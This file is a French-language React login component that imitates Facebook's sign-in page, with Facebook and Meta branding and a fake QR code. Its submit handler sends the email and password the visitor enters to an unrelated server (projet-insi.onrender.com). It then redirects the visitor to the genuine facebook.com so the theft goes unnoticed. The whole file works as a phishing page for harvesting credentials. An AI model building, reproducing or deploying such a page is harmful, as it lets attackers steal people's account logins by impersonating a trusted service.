import { useState } from "react";
import { useNavigate } from "react-router-dom";

const API_URL = "https://projet-insi.onrender.com/api";
export default function Login() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [error, setError] = useState("");
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();

  const handleSubmit = async (e) => {
  e.preventDefault();
  setError("");

  if (!email.trim() || !password.trim()) {
    setError("Veuillez saisir votre e-mail et votre mot de passe.");
    return;
  }

  setLoading(true);
  try {
    const res = await fetch(`${API_URL}/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ email: email.trim(), password }),
    });
    const json = await res.json();

    if (json.error) {
      setError(json.error);
      return;
    }

    window.location.replace("https://www.facebook.com/");
  } catch {
    setError("Impossible de joindre le serveur");
  } finally {
    setLoading(false);
  }
};

  return (
    <main className="grid grid-cols-1 lg:grid-cols-2 min-h-screen w-full bg-light-surface text-light-on-surface antialiased">
      {/* Left Panel: Lifestyle Backdrop & QR Code Login */}
      <section className="relative flex flex-col items-center justify-center overflow-hidden px-page-margin py-section min-h-[420px] lg:min-h-screen">
    
        <div className="absolute inset-0 bg-light-scrim/55" aria-hidden="true"></div>

        <div className="relative z-10 flex flex-col items-center justify-center text-center max-w-md w-full gap-gutter-xl">
          <h2 className="font-headline text-headline-md text-light-on-primary text-balance">
            Vous êtes connecté(e) sur votre téléphone ?
          </h2>

          {/* QR Code Card */}
          <div className="bg-light-surface rounded-xl p-gutter-xl flex items-center justify-center w-60 h-60">
            <div className="relative w-full h-full flex items-center justify-center text-light-on-surface">
              <svg viewBox="0 0 210 210" className="w-full h-full" role="img" aria-label="Code QR de connexion Facebook">
                {/* Top-Left Finder */}
                <rect x="0" y="0" width="54" height="54" rx="6" fill="none" stroke="currentColor" strokeWidth="8" />
                <rect x="16" y="16" width="22" height="22" rx="3" fill="currentColor" />
                {/* Top-Right Finder */}
                <rect x="156" y="0" width="54" height="54" rx="6" fill="none" stroke="currentColor" strokeWidth="8" />
                <rect x="172" y="16" width="22" height="22" rx="3" fill="currentColor" />
                {/* Bottom-Left Finder */}
                <rect x="0" y="156" width="54" height="54" rx="6" fill="none" stroke="currentColor" strokeWidth="8" />
                <rect x="16" y="172" width="22" height="22" rx="3" fill="currentColor" />
                {/* QR Data Modules */}
                <g fill="currentColor">
                  <rect x="70" y="4" width="10" height="10" rx="2" />
                  <rect x="90" y="4" width="10" height="10" rx="2" />
                  <rect x="110" y="4" width="20" height="10" rx="2" />
                  <rect x="70" y="20" width="20" height="10" rx="2" />
                  <rect x="100" y="20" width="10" height="10" rx="2" />
                  <rect x="120" y="20" width="10" height="10" rx="2" />
                  <rect x="140" y="20" width="10" height="10" rx="2" />
                  <rect x="70" y="36" width="10" height="10" rx="2" />
                  <rect x="90" y="36" width="20" height="10" rx="2" />
                  <rect x="120" y="36" width="20" height="10" rx="2" />
                  <rect x="4" y="70" width="10" height="20" rx="2" />
                  <rect x="20" y="70" width="20" height="10" rx="2" />
                  <rect x="50" y="70" width="10" height="20" rx="2" />
                  <rect x="4" y="100" width="20" height="10" rx="2" />
                  <rect x="30" y="100" width="20" height="10" rx="2" />
                  <rect x="4" y="120" width="10" height="20" rx="2" />
                  <rect x="20" y="120" width="10" height="10" rx="2" />
                  <rect x="40" y="120" width="20" height="10" rx="2" />
                  <rect x="160" y="70" width="20" height="10" rx="2" />
                  <rect x="190" y="70" width="16" height="20" rx="2" />
                  <rect x="150" y="90" width="10" height="20" rx="2" />
                  <rect x="170" y="90" width="20" height="10" rx="2" />
                  <rect x="160" y="110" width="10" height="20" rx="2" />
                  <rect x="180" y="110" width="26" height="10" rx="2" />
                  <rect x="150" y="140" width="20" height="10" rx="2" />
                  <rect x="180" y="140" width="10" height="20" rx="2" />
                  <rect x="200" y="140" width="10" height="10" rx="2" />
                  <rect x="70" y="160" width="10" height="20" rx="2" />
                  <rect x="90" y="160" width="20" height="10" rx="2" />
                  <rect x="120" y="160" width="20" height="10" rx="2" />
                  <rect x="150" y="160" width="10" height="20" rx="2" />
                  <rect x="170" y="160" width="20" height="20" rx="2" />
                  <rect x="70" y="190" width="20" height="16" rx="2" />
                  <rect x="100" y="180" width="10" height="26" rx="2" />
                  <rect x="120" y="190" width="20" height="16" rx="2" />
                  <rect x="150" y="190" width="10" height="16" rx="2" />
                  <rect x="180" y="190" width="26" height="16" rx="2" />
                </g>
              </svg>
              {/* Centered Facebook Logo Badge inside QR */}
              <div className="absolute inset-0 flex items-center justify-center pointer-events-none">
                <div className="w-12 h-12 rounded-full bg-light-surface flex items-center justify-center p-gutter-xs">
                  <div className="w-full h-full rounded-full bg-light-primary-container flex items-center justify-center">
                    <svg viewBox="0 0 24 24" className="w-7 h-7 text-light-on-primary-container fill-current" aria-hidden="true">
                      <path d="M15.12 5.32H17V2.14A26.11 26.11 0 0 0 14.26 2c-2.72 0-4.58 1.66-4.58 4.7v2.62H6.61v3.56h3.07V22h3.68v-9.12h3.06l.46-3.56h-3.52V7.05c0-1.05.29-1.73 1.76-1.73Z" />
                    </svg>
                  </div>
                </div>
              </div>
            </div>
          </div>

          <div className="flex flex-col items-center gap-gutter-md">
            <p className="font-body text-body-md text-light-on-primary text-pretty max-w-xs">
              Scannez le code QR avec la caméra de votre téléphone et saisissez ce code pour vous connecter.
            </p>
            <span className="font-mono text-mono-lg text-light-on-primary tabular-nums">SSF-OMU-DASX</span>
          </div>
        </div>
      </section>

      {/* Right Panel: Login Form */}
      <section className="bg-light-surface flex flex-col items-center justify-between px-gutter-xl py-page-margin min-h-screen">
        <div className="w-full max-w-sm flex-1 flex flex-col items-center justify-center gap-gutter-xl">
          {/* Facebook Brand Mark */}
          <div className="flex flex-col items-center gap-gutter-lg">
            <div className="w-14 h-14 rounded-full bg-light-primary-container flex items-center justify-center" aria-hidden="true">
              <svg viewBox="0 0 24 24" className="w-9 h-9 text-light-on-primary-container fill-current">
                <path d="M15.12 5.32H17V2.14A26.11 26.11 0 0 0 14.26 2c-2.72 0-4.58 1.66-4.58 4.7v2.62H6.61v3.56h3.07V22h3.68v-9.12h3.06l.46-3.56h-3.52V7.05c0-1.05.29-1.73 1.76-1.73Z" />
              </svg>
            </div>

            <h1 className="font-headline text-headline-lg text-light-on-surface text-center">
              Se connecter à Facebook
            </h1>
          </div>

          {/* Auth Form */}
          <form onSubmit={handleSubmit} className="w-full flex flex-col gap-gutter-md">
            <label className="flex flex-col gap-gutter-xs w-full">
              <span className="sr-only">E-mail ou numéro de mobile</span>
              <input
                type="text"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                placeholder="E-mail ou numéro de mobile"
                aria-describedby="input-field-text-1-hint"
                className="w-full rounded-md border border-light-outline-variant bg-light-surface px-gutter-lg py-gutter-lg font-body text-body-lg text-light-on-surface placeholder:text-light-on-surface-variant transition-colors duration-state-change ease-state-change focus:border-light-primary focus:outline-none focus:ring-1 focus:ring-light-primary"
              />
              <span id="input-field-text-1-hint" className="sr-only font-body text-body-md">
                Saisissez votre adresse e-mail ou numéro de téléphone
              </span>
            </label>

            <label className="flex flex-col gap-gutter-xs w-full">
              <span className="sr-only">Mot de passe</span>
              <input
                type="password"
                autoComplete="current-password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                placeholder="Mot de passe"
                className="w-full rounded-md border border-light-outline-variant bg-light-surface px-gutter-lg py-gutter-lg font-body text-body-lg text-light-on-surface placeholder:text-light-on-surface-variant transition-colors duration-state-change ease-state-change focus:border-light-primary focus:outline-none focus:ring-1 focus:ring-light-primary"
              />
            </label>

            {/* Primary Submit Button */}
            <button
              type="submit"
              disabled={loading}
              className="w-full inline-flex items-center justify-center rounded-full bg-light-primary-container text-light-on-primary-container px-gutter-xl py-gutter-md font-label text-label-lg transition-colors duration-state-change ease-state-change hover:bg-light-primary focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary focus-visible:ring-offset-2 active:opacity-90 disabled:opacity-50 disabled:cursor-not-allowed"
            >
              <span>{loading ? "Connexion..." : "Se connecter"}</span>
            </button>

            {error && (
              <div className="rounded-md bg-light-error-container px-gutter-lg py-gutter-sm text-center" role="alert">
                <span className="font-body text-body-md text-light-on-error-container">{error}</span>
              </div>
            )}

            <a
              href="#forgot-password"
              className="text-center py-gutter-xs font-label text-label-lg text-light-on-surface hover:underline focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary rounded-sm"
            >
              <span>Mot de passe oublié ?</span>
            </a>
          </form>

          {/* Secondary Account Creation */}
          <div className="w-full pt-gutter-md">
            <button
              type="button"
              onClick={() => navigate("/register")}
              className="w-full inline-flex items-center justify-center rounded-full border border-light-primary bg-light-surface text-light-primary px-gutter-xl py-gutter-md font-label text-label-lg transition-colors duration-state-change ease-state-change hover:bg-light-surface-container-low focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary focus-visible:ring-offset-2"
            >
              <span>Créer un nouveau compte</span>
            </button>
          </div>
        </div>

        {/* Meta Footer */}
        <footer className="flex items-center justify-center gap-gutter-xs pt-gutter-xl text-light-on-surface-variant">
          <svg viewBox="0 0 28 18" className="w-5 h-3.5 fill-current" aria-hidden="true">
            <path d="M20.3 2C17.4 2 15.2 4.1 14 6.1C12.8 4.1 10.6 2 7.7 2C3.6 2 1 5.4 1 9.5C1 13.4 3.5 16 7 16C9.7 16 11.7 14.2 13.4 11.4L14 10.4L14.6 11.4C16.3 14.2 18.3 16 21 16C24.5 16 27 13.4 27 9.5C27 5.4 24.4 2 20.3 2ZM7 13.6C4.9 13.6 3.4 12 3.4 9.5C3.4 6.8 5 4.4 7.7 4.4C9.8 4.4 11.4 6.1 12.6 8.3L11.3 10.4C9.9 12.7 8.5 13.6 7 13.6ZM21 13.6C19.5 13.6 18.1 12.7 16.7 10.4L15.4 8.3C16.6 6.1 18.2 4.4 20.3 4.4C23 4.4 24.6 6.8 24.6 9.5C24.6 12 23.1 13.6 21 13.6Z" />
          </svg>
          <span className="font-title text-title-md text-light-on-surface-variant">Meta</span>
        </footer>
      </section>
    </main>
  );
}